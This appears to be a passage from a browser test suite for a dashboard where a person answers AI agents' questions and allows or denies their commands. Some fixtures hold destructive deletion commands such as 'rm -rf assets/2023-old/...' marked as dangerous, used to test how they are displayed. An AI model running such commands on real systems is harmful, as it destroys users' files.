def test_a_key_that_was_taken_back_closes_no_question(browser_api, dispatcher_page, seeded):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "q-1", kind="question", summary="Which name?")
    _open(page)
    card = _card(page, "session:a")
    card.locator("textarea").fill("the short one")
    page.route("**/api/board**", lambda route: route.continue_(headers={k: v for k, v in route.request.headers.items() if k != "x-stoner-operator"}))
    _ask(conn, "b", "q-2", kind="question", summary="Another one?")
    _refresh(page)
    expect(page.locator("#board .connect")).to_be_visible()
    expect(card.locator(".answer")).to_have_count(0)
    expect(page.locator("#board-log")).not_to_contain_text("the short one")
    page.unroute("**/api/board**")
    _ask(conn, "c", "q-3", kind="question", summary="One more?")
    _refresh(page)
    expect(card.locator("textarea")).to_have_value("the short one")


def test_a_reload_loses_neither_the_answers_nor_what_was_being_written(browser_api, dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "c-1", 90, "choice", "Which way?", ["Quick", "Clean"])
    _ask(conn, "b", "p-1", 80, summary="npm run test")
    _ask(conn, "c", "q-1", 70, "question", "Which name?")
    _ask(conn, "d", "q-2", 60, "question", "How many?")
    _open(page)
    page.wait_for_timeout(QUIET)
    _button(_card(page, "session:a"), "Clean").click()
    expect(_card(page, "session:a")).to_contain_text("You answered: Clean")
    _button(_card(page, "session:b"), "Deny").click()
    expect(_card(page, "session:b")).to_contain_text("You answered: Deny")
    _card(page, "session:c").locator("textarea").fill("the short one, because")
    _card(page, "session:d").locator("textarea").fill("closes before it is sent")
    _card(page, "session:c", "mine").locator(".open").click()
    page.locator("#reply-body").fill("By the way")
    _close(conn, "q-2")
    page.on("dialog", lambda dialog: dialog.accept())
    page.reload()
    history = page.locator("#board-log")
    history.locator("summary").click()
    expect(history).to_contain_text('Work of a: "Which way?" You answered: Clean')
    expect(history).to_contain_text('Work of b: "npm run test" You answered: Deny')
    expect(_card(page, "session:d").locator(".left textarea")).to_have_value("closes before it is sent")
    assert history.locator("li", has_text="You answered: Clean").count() == 1
    expect(_card(page, "session:c").locator("textarea")).to_have_value("the short one, because")
    history.get_by_role("button", name="You answered: Clean").click()  # each line leads to its agent
    expect(page.locator("#board-pane-title")).to_have_text("Work of a")
    page.locator("#board-pane").get_by_role("button", name="Write to change the answer").click()
    expect(page.locator("#reply-body")).to_have_value(re.compile('I answered "Clean" to "Which way\\?"'))
    page.locator("#board-pane .x").click()
    page.wait_for_timeout(QUIET)  # the cards have just moved
    _card(page, "session:c", "mine").locator(".open").click()
    expect(page.locator("#reply-body")).to_have_value("By the way")
    status, _, raw = browser_api("/api/board", operator=False)
    assert status == 200 and "given" not in json.loads(raw) and b"Which way" not in raw  # only for the connected browser


def test_the_field_for_other_words_says_so_and_stays_out_of_the_question(dispatcher_page, seeded):
    from tests.test_top_web import _waiting_reply
    page, expect = dispatcher_page
    conn, tid = seeded
    handoff, question = _waiting_reply(conn, tid, time.time() - 120)
    _open(page)
    _card(page, "session:web-sid", "mine").locator(".open").click()
    beside = page.locator("#reply-quote")
    expect(beside).to_have_text("This does not answer the question above.")
    page.locator("#reply-body").fill("Something else")
    expect(beside).to_have_text("This does not answer the question above.")  # the hint in the field is gone by now
    with page.expect_response("**/api/messages") as sent:
        page.locator("#reply-send").click()
    assert sent.value.status == 200
    parent, refs = conn.execute("SELECT reply_to, refs FROM message WHERE body = 'Something else'").fetchone()
    assert parent == handoff and question not in (refs or "")
    assert conn.execute("SELECT cleared_at FROM session_wait WHERE session_id='web-sid'").fetchone() == (None,)


def test_nothing_is_wider_than_a_phone_with_large_text(dispatcher_page, seeded):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", summary="rm -rf assets/2023-old/and/a/longer/name", danger="rm -rf")
    _open(page, 195, 422)
    _card(page, "session:a").locator(".open").click()
    expect(page.locator("#board-pane .request code")).to_be_visible()
    assert page.evaluate("() => document.scrollingElement.scrollWidth") <= 195
    for part in ("code", "input", "button"):
        for box in page.locator(f"#board-pane .request {part}").all():
            assert box.bounding_box()["x"] + box.bounding_box()["width"] <= 195


def test_who_is_stuck_longest_comes_first(dispatcher_page, seeded):
    page, expect = dispatcher_page
    conn, _ = seeded
    now = time.time()
    with conn:
        for n, ago in enumerate((600, 7200, 3600)):
            _claude_session(conn, f"s{n}", now, f"s{n}")
            tasks.add(conn, f"Stuck for {ago}", now, owner=f"s{n}")
            _turn(conn, f"s{n}", now - ago - 60, now - ago)
    _open(page)
    names = page.locator('[data-column="work"] .card .open').all_text_contents()
    assert [name for name in names if name.startswith("Stuck")] == ["Stuck for 7200", "Stuck for 3600", "Stuck for 600"]


def _given(browser_api):
    return [(item["title"], item["asked"], item["said"]) for item in json.loads(browser_api("/api/board")[2])["given"]]


def test_the_record_names_the_work_that_asked(browser_api, seeded):
    from tests.test_top_web import _send_top
    conn, tid = seeded
    now = time.time()
    waittab.mark(conn, "web-sid", lanes.ASK_REASON, now - 120, move=False)
    row, = [card["requests"][0] for card in json.loads(browser_api("/api/board")[2])["cards"] if card.get("requests")]
    status, _ = _send_top(browser_api, {**row["message"], "binding": row["binding"], "body": "gold"})
    assert status == 200
    with conn:
        tasks.add(conn, "Unrelated work that came later", now + 5, owner="web-sid")
    assert _given(browser_api) == [("Visible task", "", "gold")]


def test_a_press_that_the_terminal_refused_is_no_answer(browser_api, seeded, monkeypatch):
    """It was allowed elsewhere afterwards. The record must not say that the user pressed that here, nor what they pressed in vain."""
    conn, _ = seeded
    _ask(conn, "a", "a-1", summary="make one")
    screen = []
    _real_terminal(monkeypatch, "something else", lambda *_: True)

    def press(answer):
        return json.loads(browser_api("/api/sessions/a/answer", method="POST", same_origin=True, payload={"token": "a-1", "answer": answer})[2])["answered"]
    assert press("n") is False and _given(browser_api) == []
    with conn:
        conn.execute("UPDATE remote_ask SET state='done', answer='y', answered_at=?", (time.time(),))
    assert _given(browser_api) == [] and not screen


def test_an_answer_that_broke_off_is_not_forgotten_by_a_reload(dispatcher_page, seeded, delivered):
    """Safari breaks the request off before the page goes. After the reload the question looked as if nobody had pressed."""
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "p-1", summary="npm run test")
    _open(page)
    page.wait_for_timeout(QUIET)
    page.route("**/answer", lambda route: route.abort())
    _button(_card(page, "session:a"), "Allow").click()
    expect(_card(page, "session:a")).to_contain_text("It is unknown whether this arrived.")
    page.reload()
    expect(_card(page, "session:a")).to_contain_text("It is unknown whether this arrived.")
    page.unroute("**/answer")
    page.wait_for_timeout(QUIET)
    _button(_card(page, "session:a"), "Allow").click()
    expect(_card(page, "session:a")).to_contain_text("You answered: Allow")
    assert delivered == [("p-1", "y")]


def test_an_answer_on_its_way_is_not_forgotten_by_a_reload(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "p-1", summary="npm run test")
    long = "a rather long answer " * 14
    _ask(conn, "b", "q-1", 50, "question", "Which name?")
    _open(page)
    page.wait_for_timeout(QUIET)
    _card(page, "session:b").locator("textarea").fill(long)
    page.wait_for_timeout(QUIET)  # the field has grown
    _button(_card(page, "session:b"), "Send answer").click()
    expect(_card(page, "session:b")).to_contain_text("You answered: a rather long")
    _refresh(page)
    page.locator("#board-log summary").click()  # the page and the server know the same answer
    assert page.locator("#board-log li", has_text="a rather long answer").count() == 1
    page.locator("#board-log summary").click()
    page.route("**/answer", lambda route: None)  # it never comes back
    _button(_card(page, "session:a"), "Allow").click()
    expect(_card(page, "session:a")).to_contain_text("Sending: Allow")
    page.on("dialog", lambda dialog: dialog.accept())
    page.reload()
    expect(_card(page, "session:a")).to_contain_text("It is unknown whether this arrived.")
    page.locator("#board-log summary").click()
    assert page.locator("#board-log li", has_text="a rather long answer").count() == 1
    assert page.evaluate("sessionStorage.getItem('stoner-top-unsent')") is None  # a copy of this tab starts empty


def test_an_earlier_answer_is_corrected_from_the_history(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "c-1", 90, "choice", "Which way?", ["Quick", "Clean"])
    _open(page)
    page.wait_for_timeout(QUIET)
    _button(_card(page, "session:a"), "Quick").click()
    expect(_card(page, "session:a")).to_contain_text("You answered: Quick")
    _close(conn, "c-1", "done")
    _ask(conn, "a", "p-1", 10, summary="npm run test")
    page.reload()
    page.wait_for_timeout(QUIET)
    _button(_card(page, "session:a"), "Allow").click()
    expect(_card(page, "session:a")).to_contain_text("You answered: Allow")
    page.locator("#board-log summary").click()
    page.locator("#board-log").get_by_role("button", name="Which way?").click()
    pane = page.locator("#board-pane")
    expect(pane).to_contain_text("Which way? You answered: Quick")
    pane.get_by_role("button", name="Write to change the answer").click()
    expect(page.locator("#reply-body")).to_have_value(re.compile('I answered "Quick" to "Which way\\?"'))
    thread = pane.locator("#reply-history article")  # the conversation has both questions and both answers
    expect(thread.filter(has_text="Which way?")).to_contain_text("Quick")
    expect(thread.filter(has_text="npm run test")).to_contain_text("Allow")
    page.locator("#board-log summary").click()
    page.keyboard.press("Escape")
    expect(page.locator("#board-log ul")).to_be_hidden()
    expect(pane).to_be_visible()


def test_a_question_that_only_a_channel_holds_waits_in_the_list_too(browser_api, seeded):
    from tests.test_top_web import _rows
    conn, _ = seeded
    _ask(conn, "a", "q-1", 300, "question", "Which name?")
    row, = [row for row in _rows(browser_api) if row["cells"][2] == "Work of a"]
    assert row["state"] == "waiting-user" and row["ask"]["token"] == "q-1"
    with conn:
        conn.execute("UPDATE remote_ask SET state='done', answered_at=?, answer='x'", (time.time(),))
    row, = [row for row in _rows(browser_api) if row["cells"][2] == "Work of a"]
    assert row["state"] != "waiting-user"


def test_the_list_says_that_typed_words_do_not_choose(dispatcher_page, seeded):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "c-1", 90, "choice", "Which way?", ["Quick", "Clean"])
    page.set_viewport_size({"width": 1440, "height": 900})
    page.locator('#views [data-view="tasks"]').click()
    _refresh(page)
    page.locator("#results").get_by_text("Work of a").first.click()
    expect(page.locator("#reply-quote")).to_have_text("This does not answer the question above.")
    expect(page.locator("#reply-body")).to_have_attribute("placeholder", "Something else to tell it")


def test_a_press_that_came_too_early_leaves_the_prompt_waiting(browser_api, seeded):
    """Two prompts at once, recorded in the other order. The second is pressed before its dialog is drawn, so the server closes it."""
    from tests.test_top_board import _board
    conn, _ = seeded
    now = time.time()
    _ask(conn, "a", "b-1", 60, summary="make two")
    _ask(conn, "a", "a-1", 59.9, summary="sleep 100")
    with conn:
        _turn(conn, "a", now - 100)
        conn.execute("UPDATE remote_ask SET state='done', answer='y', answered_at=? WHERE token='a-1'", (now - 20,))
        conn.execute("UPDATE remote_ask SET state='stale', answer='y', answered_at=? WHERE token='b-1'", (now - 18,))
    assert _board(browser_api)[1]["session:a"]["column"] == "mine"
    with conn:  # the tool of that prompt has ended
        conn.execute("UPDATE remote_ask SET closed_at=? WHERE token='b-1'", (now,))
    assert _board(browser_api)[1]["session:a"]["column"] == "work"


def test_a_mouse_on_a_card_without_buttons_does_not_move_the_buttons(dispatcher_page, seeded):
    """A new question comes between them. The card under the mouse was held, and Allow went up to where another button had been."""
    from tests.test_top_board import _run
    page, expect = dispatcher_page
    conn, _ = seeded
    now = time.time()
    for n in range(6):
        _ask(conn, f"s{n}", f"s{n}-1", 90 - n, summary=f"command {n}")
    with conn:
        _claude_session(conn, "r", now, "r")
        tasks.add(conn, "Work of r", now, owner="r")
        _run(conn, "run1", "r", now)
    _open(page)
    page.locator("#board .mine .body").evaluate("el => { el.scrollTop = el.scrollHeight; }")
    waiting = _card(page, "session:r")
    expect(waiting).to_be_in_viewport()
    assert not waiting.locator(".answer button").count()
    waiting.hover()
    page.wait_for_timeout(2000)  # a list that is being scrolled is not drawn
    was = _button(_card(page, "session:s5"), "Allow").bounding_box()
    _ask(conn, "late", "late-1", 1)
    _refresh(page)
    expect(_card(page, "session:late")).to_be_attached()
    assert _button(_card(page, "session:s5"), "Allow").bounding_box() == was


def test_the_chat_calls_the_agent_by_its_name(dispatcher_page, seeded):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90)
    _transcript("a", [("user", "Please go on"), ("assistant", "I need the network for this")])
    _open(page)
    _card(page, "session:a").locator(".open").click()
    said = page.locator("#board-pane #reply-history article", has_text="I need the network")
    expect(said.locator("strong")).to_have_text("Claude")


def test_text_stays_in_view_when_its_question_was_answered_elsewhere(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    now = time.time()
    _ask(conn, "a", "a-1", kind="question", summary="Which name?")
    _ask(conn, "b", "b-1", 30)
    _open(page)
    card = _card(page, "session:a")
    card.locator("textarea").fill("a long answer")
    with conn:
        conn.execute("UPDATE remote_ask SET state='done', answer='x', answered_at=? WHERE token='a-1'", (now,))
        _turn(conn, "a", now)
    _refresh(page)
    expect(_card(page, "session:a", "mine").locator(".answer.left textarea")).to_be_focused()
    expect(page.locator('[data-column="mine"] .name span')).to_have_text("1")  # only what waits is counted
    expect(page.locator('#board [data-card="session:a"]')).to_have_count(1)  # not in "Working" as well
    page.wait_for_timeout(6000)
    expect(card.locator("textarea")).to_have_value("a long answer")
    page.locator("#board-skip").focus()
    page.keyboard.press("Enter")
    expect(_card(page, "session:b").locator(".ask")).to_be_focused()
    page.wait_for_timeout(QUIET)
    _button(card, "Discard").click()
    expect(_card(page, "session:a", "work")).to_be_visible()
    page.reload()
    expect(_card(page, "session:a", "work")).to_be_visible()


def test_the_words_that_change_an_answer_are_about_the_line_above_them(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90, summary="npm run migrate")
    _open(page)
    _card(page, "session:a").locator(".open").click()
    pane, field = page.locator("#board-pane"), page.locator("#reply-body")
    change = pane.get_by_role("button", name="Write to change the answer")
    page.wait_for_timeout(QUIET)
    _button(pane, "Deny").click()
    expect(pane.locator(".said[data-sign]")).to_have_text("You answered: Deny")
    expect(change).to_be_visible()
    _ask(conn, "a", "a-2", 5, summary="npm run test")
    _refresh(page)
    page.wait_for_timeout(QUIET)
    _button(pane, "Allow").click()
    expect(pane.locator(".said[data-sign]")).to_have_text("You answered: Allow")
    change.click()
    expect(field).to_have_value(re.compile('"Allow" to "npm run test"'))
    field.fill("")
    for asked, said in (("npm run migrate", "Deny"), ("npm run test", "Allow"), ("npm run migrate", "Deny")):
        page.locator("#board-log summary").click()
        page.locator("#board-log").get_by_role("button", name=asked).click()
        expect(pane).to_contain_text(f"{asked} You answered: {said}")
        change.click()
        expect(field).to_have_value(re.compile(f'"{said}" to "{asked}"'))
        field.fill("")


def test_a_question_that_was_answered_in_the_terminal_waits_nowhere(browser_api, seeded):
    from tests.test_top_board import _board
    from tests.test_top_web import _rows
    conn, _ = seeded
    now = time.time()
    _ask(conn, "a", "q-1", 300, "question", "Which name?")
    assert tasks.question_since(conn, "a", now) == pytest.approx(now - 300, abs=1)
    with conn:
        _turn(conn, "a", now - 200)
    assert tasks.question_since(conn, "a", now) is None
    row, = [row for row in _rows(browser_api) if row["cells"][2] == "Work of a"]
    assert row["state"] == "working" and not row.get("ask")
    assert _board(browser_api)[1]["session:a"]["column"] == "work"


def test_the_history_keeps_the_keyboard_where_it_is(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    for n, sid in enumerate("abc"):
        _ask(conn, sid, f"{sid}-1", 90 - n, summary=f"command {sid}")
    _open(page)
    page.wait_for_timeout(QUIET)
    for sid in "ab":
        _button(_card(page, f"session:{sid}"), "Allow").click()
        expect(_card(page, f"session:{sid}")).to_contain_text("You answered: Allow")
    page.locator("#board-log summary").click()
    line = page.locator("#board-log").get_by_role("button", name="command a")
    line.focus()
    _refresh(page)
    _ask(conn, "d", "d-1", 1)
    with conn:
        _turn(conn, "c", time.time())
        conn.execute("UPDATE remote_ask SET state='stale' WHERE token='c-1'")
        conn.execute("UPDATE session_wait SET cleared_at=? WHERE session_id='c'", (time.time(),))
    _refresh(page)
    expect(page.locator("#board-log ul")).to_contain_text("moved to")
    expect(line).to_be_focused()


@pytest.mark.parametrize("width", [853, 1000])
def test_the_history_opens_inside_the_window(dispatcher_page, seeded, delivered, width):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90, summary="a rather long command --with=" + "x" * 60)
    _open(page, width, 533)
    for n in range(4):
        _ask(conn, f"n{n}", f"n{n}-1", 9 - n)
    _refresh(page)
    expect(page.locator("#board-new")).to_be_visible()  # it pushes the history to the right
    deny = _button(_card(page, "session:a"), "Deny")
    deny.scroll_into_view_if_needed()
    page.wait_for_timeout(QUIET)
    deny.click()
    expect(page.locator("#board-log")).to_be_visible()
    page.locator("#board-log summary").click()
    inside = """width => { const {left, right} = document.querySelector("#board-log ul").getBoundingClientRect(); return left >= 0 && right <= width; }"""
    page.wait_for_function(inside, arg=width)  # it takes its place just after it opened
    # More questions come while it is open: the line before it grows and pushes it.
    at = page.locator("#board-log").bounding_box()["x"]
    for n in range(4, 11):
        _ask(conn, f"n{n}", f"n{n}-1", 1)
    _refresh(page)
    expect(page.locator("#board-new")).to_contain_text("1")
    page.evaluate("() => { document.getElementById('board-new').style.paddingInline = '30px'; }")  # a longer language
    _ask(conn, "last", "last-1", 1)
    _refresh(page)
    expect(_card(page, "session:last")).to_have_count(1)
    assert page.locator("#board-log").bounding_box()["x"] > at + 6
    page.wait_for_function(inside, arg=width)


def test_a_message_beside_a_question_is_confirmed_where_it_was_written(dispatcher_page, seeded):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90)
    _transcript("a", [("assistant", "I need the network for this")])
    _open(page, 1440, 1000)
    _card(page, "session:a").locator(".open").click()
    pane, line = page.locator("#board-pane"), page.locator("#reply-quote")
    page.locator("#reply-body").fill("Use the other branch")
    allow = _button(pane, "Allow")
    was = allow.bounding_box()
    page.locator("#reply-send").click()
    expect(line).to_contain_text("Sent. The question above still waits for an answer.")
    expect(line).to_be_in_viewport()
    assert allow.bounding_box()["y"] == pytest.approx(was["y"], abs=1)  # WebKit rounds the line to half a pixel
    page.locator("#reply-body").fill("And")
    expect(line).to_contain_text("This does not answer the question above.")


def test_a_double_tap_on_an_answer_does_not_open_the_chat(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    for n, sid in enumerate("ab"):
        _ask(conn, sid, f"{sid}-1", 90 - n)
    _open(page, 390, 844)
    page.wait_for_timeout(QUIET)
    at = _button(_card(page, "session:a"), "Allow").bounding_box()
    x, y = at["x"] + at["width"] / 2, at["y"] + at["height"] / 2
    page.mouse.click(x, y)
    page.wait_for_timeout(200)
    page.mouse.click(x, y)
    expect(_card(page, "session:a")).to_contain_text("You answered: Allow")
    expect(page.locator("#board-pane")).to_be_hidden()
    assert delivered == [("a-1", "y")]


def test_the_word_may_be_typed_as_the_button_says_it(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90, summary="rm -rf old", danger="삭제")
    _open(page)
    _card(page, "session:a").locator(".open").click()
    pane = page.locator("#board-pane")
    pane.locator(".answer input:not(.deny-why)").fill("Allow")
    page.wait_for_timeout(QUIET)
    _button(pane, "Allow").click()
    expect(pane).to_contain_text("You answered: Allow")
    assert delivered == [("a-1", "y")]


def test_a_conversation_holds_every_answer_once_and_whole(browser_api, seeded):
    conn, _ = seeded
    long = "a rather long answer " * 14
    _ask(conn, "old", "o-1", 900, "question", "Before?")
    _ask(conn, "a", "a-1", 100, "question", "Which name?")
    now = time.time()
    _transcript("a", [("user", long.replace(" answer", "\nanswer"), {"timestamp": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(now - 9))})])
    with conn:
        conn.execute("UPDATE agent_session SET continued_in='a', ended_at=? WHERE session_id='old'", (now - 500,))
        for n, (token, sid, said) in enumerate([("o-1", "old", "first"), ("a-1", "a", long.strip())]):
            conn.execute("UPDATE remote_ask SET state='done', answer=?, answered_at=? WHERE token=?", (said, now, token))
            conn.execute("INSERT INTO event_log(ts,kind,summary,payload,source) VALUES(?,'web_answer','x',?,'top')",
                         (now - 10 + n, json.dumps({"token": token, "session": sid, "work": None})))
        conn.executemany("INSERT INTO event_log(ts,kind,summary,payload,source) VALUES(?,'web_answer','x',?,'top')",
                         [(now, json.dumps({"token": "none", "session": "b", "work": None})) for _ in range(70)])
    rows = json.loads(browser_api("/api/sessions/a/timeline")[2])["rows"]
    said = [row["text"] for row in rows if row["kind"] == "answer"]
    assert said == ["first"]  # the other one stands there as what the user typed
    assert sum((row.get("text") or "").split() == long.split() for row in rows) == 1


def test_a_message_that_takes_an_answer_back_is_in_the_record(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90, summary="ls -la")
    _open(page, 1280, 800)
    page.wait_for_timeout(QUIET)
    _button(_card(page, "session:a"), "Allow").click()
    expect(_card(page, "session:a")).to_contain_text("You answered: Allow")
    page.wait_for_timeout(QUIET)
    _card(page, "session:a").locator(".open").click()
    pane = page.locator("#board-pane")
    expect(pane.locator(".said[data-sign]")).to_have_text("ls -la You answered: Allow")
    page.locator("#reply-body").fill("Do not push yet")
    page.locator("#reply-send").click()
    expect(pane.locator(".said[data-sign]")).to_have_text("ls -la You answered: Allow You wrote to it after that.")
    expect(pane).to_contain_text("It has not read your message yet.")  # it works, and that says nothing about the message
    with conn:
        conn.execute("INSERT INTO delivery(message_id,session_id,adapter,status,delivered_at,acked_at) SELECT id,'a','hook-inject','delivered',?,? "
                     "FROM message WHERE sender='user'", (time.time(), time.time()))
    _refresh(page)
    expect(pane).to_contain_text("It has read your message.")
    lines = page.locator("#board-log li")
    page.locator("#board-log summary").click()
    expect(lines.first).to_contain_text("Work of a: You wrote: Do not push yet")
    expect(lines.nth(1)).to_contain_text('Work of a: "ls -la" You answered: Allow')


@pytest.mark.parametrize("size", [(1280, 800), (1440, 1000), (390, 844)])
def test_the_newest_message_is_in_view(dispatcher_page, seeded, delivered, size):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90)
    _transcript("a", [("assistant", f"Step {n} of the work, with a few words about what was done and why") for n in range(30)])
    _open(page, *size)
    page.wait_for_timeout(QUIET)
    _button(_card(page, "session:a"), "Allow").click()
    expect(_card(page, "session:a")).to_contain_text("You answered: Allow")
    page.wait_for_timeout(QUIET)
    _card(page, "session:a").locator(".open").click()
    page.locator("#reply-body").fill("The very last word")
    page.locator("#reply-send").click()
    newest = page.locator("#board-pane #reply-history article", has_text="The very last word")
    expect(newest).to_be_in_viewport(ratio=.9)
    box, pane = newest.bounding_box(), page.locator("#board-pane").bounding_box()
    assert box["y"] + box["height"] <= pane["y"] + pane["height"]


def test_text_beside_an_answer_from_another_window_says_so(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", kind="question", summary="Which name?")
    _open(page)
    _card(page, "session:a").locator("textarea").fill("Oak")
    now = time.time()
    with conn:
        conn.execute("UPDATE remote_ask SET state='done', answer='Forest', answered_at=? WHERE token='a-1'", (now,))
        conn.execute("INSERT INTO event_log(ts,kind,summary,payload,source) VALUES(?,'web_answer','x',?,'top')",
                     (now, json.dumps({"token": "a-1", "session": "a", "work": None})))
        _turn(conn, "a", now)
    _refresh(page)
    left = _card(page, "session:a").locator(".left")
    expect(left).to_contain_text('You answered this question in another window: "Which name?" You answered: Forest')
    expect(left.locator("textarea")).to_have_value("Oak")


def test_words_carried_to_the_chat_are_never_replaced(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", kind="question", summary="Which name?")
    _open(page)
    card = _card(page, "session:a")
    card.locator("textarea").fill("first words")
    _close(conn, "a-1")
    _ask(conn, "a", "a-2", kind="question", summary="How many?")
    _refresh(page)
    card.locator(".answer:not(.left) textarea").fill("second words")
    _close(conn, "a-2")
    with conn:
        _turn(conn, "a", time.time() - 900, time.time() - 800)
    _refresh(page)
    expect(card.locator(".left")).to_have_count(2)
    page.wait_for_timeout(QUIET)
    _button(card.locator(".left").first, "Send in the chat").click()
    field, pane = page.locator("#reply-body"), page.locator("#board-pane")
    expect(field).to_have_value('My answer to "Which name?": first words')
    page.wait_for_timeout(QUIET)
    _button(pane.locator(".left"), "Send in the chat").click()
    both = 'My answer to "Which name?": first words\nMy answer to "How many?": second words'
    expect(field).to_have_value(both)
    expect(page.locator(".left")).to_have_count(0)
    pane.get_by_role("button", name="Ask it to continue").click()
    expect(field).to_have_value(re.compile("^" + re.escape(both) + "\n."))


def test_keys_typed_while_the_page_waits_to_draw_are_kept(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", kind="question", summary="Which name?")
    _open(page)
    card = _card(page, "session:a")
    card.locator("textarea").click()
    page.evaluate("document.getElementById('board-stage').dispatchEvent(new PointerEvent('pointerdown', {bubbles: true}))")  # held: it does not draw
    _close(conn, "a-1")
    _refresh(page)
    page.keyboard.type("yes, the first")
    page.evaluate("document.dispatchEvent(new PointerEvent('pointerup', {bubbles: true}))")
    expect(card.locator(".left textarea")).to_have_value("yes, the first")
    page.evaluate("() => { const now = Date.now; Date.now = () => now() + 25 * 3600000; }")
    with conn:
        conn.execute("UPDATE agent_session SET last_seen_at=last_seen_at+1")
    _refresh(page)
    expect(page.locator(".left")).to_have_count(0)  # after a day


def test_a_reply_to_a_message_names_it(dispatcher_page, seeded):
    page, expect = dispatcher_page
    conn, tid = seeded
    now = time.time() - 300
    with conn:
        conn.execute("UPDATE task SET state='done', done_at=? WHERE id=?", (now, tid))
        root = mailbox.send(conn, kind="handoff", sender="desk", to_type="session", to_value="web-sid", subject="Job", body="Do it", sender_verified=True, now=now)
        mailbox.mark_delivered(conn, [root], "web-sid", "hook-inject", now)
        mailbox.ack(conn, root, "web-sid", now, "accepted")  # makes the task
        _, second = [mailbox.send(conn, kind="reply", sender="web-sid", to_type="session", to_value="desk", reply_to=root, body=f"Report number {n}",
                                  sender_verified=True, now=now + n) for n in (1, 2)]
        _turn(conn, "web-sid", now, now + 60)
    _open(page)
    page.locator('#board [data-card="session:web-sid"] .open').click()
    page.locator("#board-pane #reply-history article", has_text="Report number 2").get_by_role("button", name="Reply").click()
    page.locator("#reply-body").fill("No, not this one")
    page.locator("#reply-send").click()
    expect(page.locator("#reply-body")).to_have_value("")
    assert conn.execute("SELECT reply_to, refs FROM message WHERE sender='user'").fetchone() == (root, json.dumps(["#" + second]))


def test_the_conversation_stays_at_its_end_when_its_room_shrinks(dispatcher_page, seeded):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90)
    _transcript("a", [("assistant", f"Step {n} of the work, with a few words about what was done and why") for n in range(30)])
    _open(page)
    _card(page, "session:a").locator(".open").click()
    last = page.locator("#board-pane #reply-history article").last
    expect(last).to_be_in_viewport()
    page.evaluate("""() => {  // a line comes above it while it scrolls by itself
      const list = document.getElementById("reply-history");
      list.scrollTop -= 2;
      list.style.flex = "0 0 90px";
    }""")
    page.wait_for_timeout(400)
    left = page.evaluate("() => { const list = document.getElementById('reply-history'); return list.scrollHeight - list.clientHeight - list.scrollTop; }")
    assert left < 3
    page.locator("#reply-history").hover()
    page.mouse.wheel(0, -400)  # but the user may read what was before
    page.wait_for_timeout(400)
    assert page.evaluate("() => { const list = document.getElementById('reply-history'); return list.scrollHeight - list.clientHeight - list.scrollTop; }") > 200


def test_a_long_answer_is_stored_whole(browser_api, seeded, monkeypatch):
    conn, _ = seeded
    typed, long = [], "a rather long answer " * 40
    _ask(conn, "a", "q-1", 30, "question", "Which name?")
    monkeypatch.setattr(remote, "_surface", lambda *_: type("Surface", (), {"kind": "cmux"})())
    monkeypatch.setattr(remote, "type_in", lambda surface, text: typed.append(text) or True)
    row, = remote._rows(conn, "token = 'q-1'")
    remote._type_answer(conn, row, long, time.time())
    assert typed == [long] and conn.execute("SELECT answer FROM remote_ask").fetchone()[0] == long


def test_the_terminal_shows_a_question_that_only_a_channel_holds(browser_api, seeded):
    from stoner import top
    conn, _ = seeded
    _ask(conn, "a", "q-1", 30, "question", "Which name?")
    assert top.waiting_for(conn, "a", time.time()) == "Which name?"


def _job(conn, tid, body="Do it"):
    """The one open task of web-sid, from a dispatcher. Its handoff ID."""
    now = time.time() - 300
    with conn:
        conn.execute("UPDATE task SET state='done', done_at=? WHERE owner='web-sid'", (now,))
        root = mailbox.send(conn, kind="handoff", sender="desk", to_type="session", to_value="web-sid", subject=body, body=body, sender_verified=True, now=now)
        mailbox.mark_delivered(conn, [root], "web-sid", "hook-inject", now)
        mailbox.ack(conn, root, "web-sid", now, "accepted")
    return root


@pytest.mark.parametrize("change", ["done", "added", "another"])
def test_no_word_is_lost_when_the_work_changes(dispatcher_page, seeded, change):
    """"Please stop before you delete the table": only "you delete the table" was sent."""
    page, expect = dispatcher_page
    conn, tid = seeded
    root = _job(conn, tid)
    now = time.time()
    with conn:
        report = mailbox.send(conn, kind="reply", sender="web-sid", to_type="session", to_value="desk", reply_to=root, body="Report number 2", sender_verified=True, now=now - 90)
        _turn(conn, "web-sid", now - 200, now - 80)
        _pr(conn, "web-sid", 7, now)
    job, = conn.execute("SELECT id FROM task WHERE handoff_id=?", (root,)).fetchone()
    field = page.locator("#reply-body")
    page.evaluate(f"openView('tasks', '{job}')")
    field.fill("Written in the list")
    _open(page)
    page.locator('#board [data-card="session:web-sid"] .open').click()
    expect(field).to_have_value("")  # the boxes of the other pages belong to a task, this one to the agent
